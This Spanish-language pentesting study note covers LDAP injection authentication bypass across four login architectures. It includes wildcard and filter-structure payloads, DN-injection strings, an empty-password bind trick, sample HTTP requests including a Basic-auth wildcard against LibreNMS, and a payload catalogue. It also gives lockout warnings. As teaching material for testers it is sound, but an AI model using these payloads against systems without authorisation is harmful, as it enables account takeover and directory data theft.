---
tags:
  - Web/Red-Team
  - LDAP
  - Pentesting/Explotacion
Descripción: "Las cuatro arquitecturas de login contra un directorio y qué payload funciona en cada una: por qué el comodín a veces entra y a veces no hace nada"
Fecha de actualización: 2026-12-27
Nota previa: "[[01 - Detección de LDAP Injection]]"
Nota siguiente: "[[03 - Exfiltración de datos y explotación ciega]]"
Area: "[[LDAP Injection.base|LDAP Injection]]"
---

El uso más directo de la LDAP injection es el **bypass de autenticación**. Pero antes del `payload` hay una pregunta que decide si alguno va a funcionar, y que el material habitual se salta: <mark style="background: #ADCCFFA6;">**cómo** comprueba la aplicación la contraseña</mark>. Hay cuatro arquitecturas de login contra un directorio, y el comodín `*` —el `payload` estrella— solo funciona en dos de ellas.

Saltarse este análisis es la causa número uno de concluir "no es vulnerable" cuando sí lo es, y al revés: de gastar quinientas peticiones contra un login donde el comodín nunca podía entrar.

# Las cuatro arquitecturas

```mermaid
flowchart TD
    A["Login con usuario + contraseña"] --> B{"¿Cómo valida<br>la contraseña?"}
    B -->|"La mete en el filtro"| C["A · Filter-based auth<br>(&(uid=U)(userPassword=P))"]
    B -->|"Busca el DN y luego hace Bind"| D["B · Search-then-bind"]
    B -->|"Construye el DN y hace Bind"| E["C · Direct bind<br>uid=U,ou=people,dc=x"]
    B -->|"No la valida"| F["D · Solo comprueba existencia"]
    C --> G["Comodín en la contraseña<br>= bypass inmediato"]
    D --> H["La inyección elige QUÉ DN,<br>el Bind sigue pidiendo la clave real"]
    E --> I["No hay filtro: DN injection<br>(RFC 4514), no de filtro"]
    F --> J["Comodín en el usuario<br>= admin sin credenciales"]
```

| # | Arquitectura | Qué hace | ¿Entra el comodín? |
| - | - | - | - |
| **A** | *Filter-based auth* | Un único `Search` con usuario **y** contraseña en el filtro; si devuelve ≥1 entrada, autentica | <mark style="background: #FFB86CA6;">Sí, bypass total</mark> |
| **B** | *Search-then-bind* | `Search` para resolver el DN del usuario, luego `Bind` con ese DN + la contraseña tecleada | <mark style="background: #FFB8EBA6;">Parcial</mark>: eliges el DN, no evitas la clave |
| **C** | *Direct bind* | Construye el DN por plantilla y hace `Bind` directamente | No: no hay filtro. Es **DN injection** |
| **D** | Solo existencia | `Search` del usuario y, si existe, lo da por autenticado (delegación mal hecha) | <mark style="background: #FF5582A6;">Sí, y es crítico</mark> |

## A · Filter-based auth — el caso de libro

```ldap
(&(uid=admin)(userPassword=password123))
```

Si la entrada se concatena sin sanitizar, controlas los dos operandos. <mark style="background: #ADCCFFA6;">El comodín `*` convierte la comparación en un filtro de presencia</mark>, que casa con cualquier entrada que **tenga** el atributo:

```ldap
# usuario=admin, contraseña=*   → autentica como admin sin su contraseña
(&(uid=admin)(userPassword=*))

# usuario=*, contraseña=*       → casa TODAS las cuentas; la app loguea con la primera
(&(uid=*)(userPassword=*))

# usuario=admin*                → casa cualquier uid que empiece por "admin"
(&(uid=admin*)(userPassword=*))
```

<mark style="background: #FFB86CA6;">La tercera variante es la que salva el día cuando el `username` real está parcialmente ofuscado</mark> (`admin_1a2b`, `svc-admin-prod`): un prefijo conocido más el comodín basta, y de paso te dice que existe.

> [!warning]+ El comodín sobre `userPassword` solo funciona si el atributo es legible por el filtro
> `(userPassword=*)` es un filtro de **presencia** y, en OpenLDAP, aplicar un filtro sobre un atributo exige nivel de acceso `search`. La ACL básica que recomienda el manual da a un anónimo solo `auth`. <mark style="background: #8000E1A6;">Si el bypass con `*` en la contraseña falla pero el `*` en el usuario sí amplía resultados, lo que tienes delante no es un filtro sanitizado: es una ACL que protege el atributo</mark>. Cambia de estrategia: inyecta estructura (abajo) en vez de comodín.

## B · Search-then-bind — la arquitectura correcta, y aun así explotable

Es el patrón recomendado y el más extendido en frameworks serios (Spring Security LDAP, `ldap3`, la mayoría de SSO):

1. La app hace `Bind` con una **cuenta de servicio**.
2. `Search` con `(uid=<entrada>)` para resolver el **DN** del usuario.
3. `Bind` con ese DN y la contraseña que tecleó el usuario. <mark style="background: #ADCCFFA6;">El Directory Server valida la credencial; la app no la ve nunca</mark>.

La contraseña no entra en ningún filtro, así que el bypass con `*` **no existe**. Pero el paso 2 sí es inyectable, y eso da tres cosas:

- **Enumeración de usuarios**: `(uid=a*)` devuelve resultado o no → oráculo de existencia por prefijo.
- **Extracción de atributos** por fuerza bruta carácter a carácter ([[03 - Exfiltración de datos y explotación ciega|nota 03]]).
- **Confusión de identidad**: si la inyección hace que el `Search` devuelva el DN de **otra** cuenta y la app no verifica que el DN resuelto corresponde a lo pedido, el `Bind` posterior se hace contra esa otra cuenta. No es un bypass —sigue hace falta *una* contraseña válida— pero sí un cambio de identidad.

> [!example]+ `CVE-2026-44671` (Zitadel) — exactamente esta arquitectura
> Zitadel, una plataforma de gestión de identidad, no escapaba el nombre de usuario antes de meterlo en el filtro de búsqueda de su proveedor LDAP. El aviso es honesto sobre el techo: <mark style="background: #FFB8EBA6;">*"does not allow for a full authentication bypass"*</mark> — pero sí permite, sin autenticar, *"blind LDAP injection"*, enumerar usuarios válidos y extraer atributos sensibles observando la diferencia entre respuestas de éxito y fallo. Versiones 2.71.11 → <3.4.10 y 4.15.0. **Lección**: en search-then-bind, el impacto se reporta como *information disclosure* / *user enumeration*, no como ATO — y aun así es un hallazgo pagable.

## C · Direct bind — no hay filtro que inyectar

```php
$dn = "uid=" . $_POST['username'] . ",ou=people,dc=example,dc=htb";
ldap_bind($conn, $dn, $_POST['password']);
```

Aquí no existe `Search`: la entrada va a un **DN**, que se rige por [RFC 4514](https://www.rfc-editor.org/rfc/rfc4514), no por 4515. El comodín es un carácter literal sin significado y los `payloads` de filtro no hacen nada. <mark style="background: #FF5582A6;">Si tus pruebas devuelven `invalidDNSyntax` (código 34), estás aquí</mark>. Lo que sí se puede intentar:

```text
# Cambiar de rama del árbol inyectando RDN y comas
admin,ou=admins,dc=example,dc=htb,ou=ignorado

# RDN multivaluado con '+' — puede alterar a qué entrada resuelve
admin+uid=otro
```

Y el ataque que de verdad rinde contra esta arquitectura **no es inyección**: es el ***unauthenticated bind***. Un `Bind` simple con DN y contraseña **vacía** es, según [RFC 4513 §5.1.2](https://www.rfc-editor.org/rfc/rfc4513#section-5.1.2), una petición de *bind anónimo*, no un intento de autenticación. Un servidor conforme debe rechazarlo con `unwillingToPerform` (53), pero <mark style="background: #FFB86CA6;">una aplicación que interprete "bind sin error" como "credenciales correctas" autentica a cualquiera con la contraseña vacía</mark>. Probar siempre contraseña vacía contra un login LDAP: cuesta una petición.

## D · Solo comprueba existencia — el fallo más grave y el más tonto

La app busca al usuario y, si la búsqueda devuelve algo, lo da por bueno. Suele aparecer cuando la autenticación real se delega en un proxy o en SSO y el código LDAP solo resuelve **autorización** (a qué grupos pertenece).

> [!example]+ `CVE-2026-109357` (LibreNMS < 26.9.0) — comodín en una cabecera
> En los modos `ldap-authorization` y `ad-authorization`, el nombre de usuario se inserta sin escapar y <mark style="background: #FF5582A6;">*"authentication only checks user existence"*</mark>. Cuando `REMOTE_USER` no lo reenvía el proxy, el usuario se toma de HTTP Basic (`PHP_AUTH_USER`). Un comodín ahí casa todos los usuarios **y todos los grupos** → acceso de administrador sin autenticar:
> ```http
> GET /api/v0/devices HTTP/1.1
> Host: librenms.target.htb
> Authorization: Basic Kjoq
> ```
> `Kjoq` es `*:*` en base64. CVSS 4.0 **9.2 CRITICAL**. La defensa correcta no es solo escapar: es que la pertenencia a grupo se evalúe contra el DN resuelto, no contra el patrón buscado.

# Bypass sin comodín: inyectar estructura

Cuando el `*` está filtrado (lo más habitual, porque es el único carácter que casi todo el mundo recuerda bloquear), se inyecta **estructura de filtro** para forzar una condición verdadera. Con usuario `admin)(|(&` y contraseña `abc)`:

```ldap
(&(uid=admin)(|(&)(userPassword=abc)))
```

<mark style="background: #8000E1A6;">El fragmento inyectado es un `OR` entre `(&)` —el `true` absoluto— y `(userPassword=abc)` —falso—, que evalúa a verdadero</mark>. La consulta queda como `(&(uid=admin)(TRUE))` y autentica como `admin`. URL-encoded en la petición:

```http
POST /login HTTP/1.1
Host: ldap.htb
Content-Type: application/x-www-form-urlencoded

username=admin%29%28%7C%28%26&password=abc%29
```

> [!warning]+ Esta variante **no es portable**: `(&)` depende de RFC 4526
> Como se detalla en la [[00 - Introducción a LDAP Injection|introducción]], `(&)` es una extensión opcional. Funciona contra OpenLDAP (que la implementa y la publica en `supportedFeatures` con el OID `1.3.6.1.4.1.4203.1.5.3`) y **no está en la gramática que Microsoft documenta para AD**. Si el `payload` con `(&)` falla contra un objetivo corporativo, no concluyas que hay filtro: prueba la versión portable, que es una tautología explícita.
>
> ```ldap
> # Portable: sustituye (&) por una presencia siempre verdadera
> # usuario = admin)(|(objectClass=*     contraseña = abc)
> (&(uid=admin)(|(objectClass=*)(userPassword=abc)))
> ```

# Catálogo de payloads por objetivo

| Objetivo | Entrada en `usuario` | Entrada en `contraseña` | Requiere |
| - | - | - | - |
| Entrar como el primer usuario | `*` | `*` | Arquitectura A |
| Entrar como `admin` | `admin` | `*` | A, y `search` sobre `userPassword` |
| Entrar como `admin`, sin comodín | `admin)(\|(objectClass=*` | `abc)` | A; portable |
| Entrar como `admin`, con `(&)` | `admin)(\|(&` | `abc)` | A + RFC 4526 |
| Usuario ofuscado con prefijo conocido | `admin*` | `*` | A |
| Enumerar existencia | `a*`, `b*`, … | cualquiera | A, B o D |
| Acceso por existencia | `*` | cualquiera / ninguna | <mark style="background: #FF5582A6;">D</mark> |
| Contraseña vacía | usuario válido | *(vacío)* | C |

> [!success]+ Cómo se ve el éxito
> Un `302` hacia la página post-login, un `Set-Cookie` de sesión, o simplemente que el cuerpo deje de decir "credenciales inválidas". En una API, un `200` con un token en vez de un `401`. <mark style="background: #FF5582A6;">Anota siempre **con qué identidad** entraste</mark> (mira el perfil, el token, el `whoami` de la app): en el `payload` `*` / `*` entras como la primera entrada del directorio, que suele ser una cuenta de servicio o de prueba, no la de un administrador — y el impacto que reportas depende de eso.

> [!danger]+ Ruido y bloqueo de cuentas
> Iterar `payloads` contra un login corporativo incrementa el contador de fallos de autenticación de cuentas **reales**. Contra AD, con una política de bloqueo típica, basta un puñado de intentos por cuenta para dejar a personas fuera de su trabajo — y eso es un incidente, no un hallazgo. Antes de fuerza-brutear: pregunta por la política de bloqueo, usa un único usuario de prueba, y recuerda que `(uid=*)` consulta **una vez** en lugar de N. El detalle de lo que queda registrado está en [[07 - Detección y telemetría de LDAP Injection]].

Con el acceso conseguido —o descartado—, el siguiente objetivo es extraer datos del directorio: [[03 - Exfiltración de datos y explotación ciega]].

> [!info]+ Fuentes
> Avisos verificados contra NVD: [`CVE-2026-44671`](https://nvd.nist.gov/vuln/detail/CVE-2026-44671) (Zitadel) y [`CVE-2026-109357`](https://nvd.nist.gov/vuln/detail/CVE-2026-109357) (LibreNMS) · bind anónimo: [RFC 4513 §5.1.2](https://www.rfc-editor.org/rfc/rfc4513#section-5.1.2) · niveles de acceso: [OpenLDAP Admin Guide §8.2.3](https://www.openldap.org/doc/admin26/access-control.html) · [OWASP — LDAP Injection](https://owasp.org/www-community/attacks/LDAP_Injection).
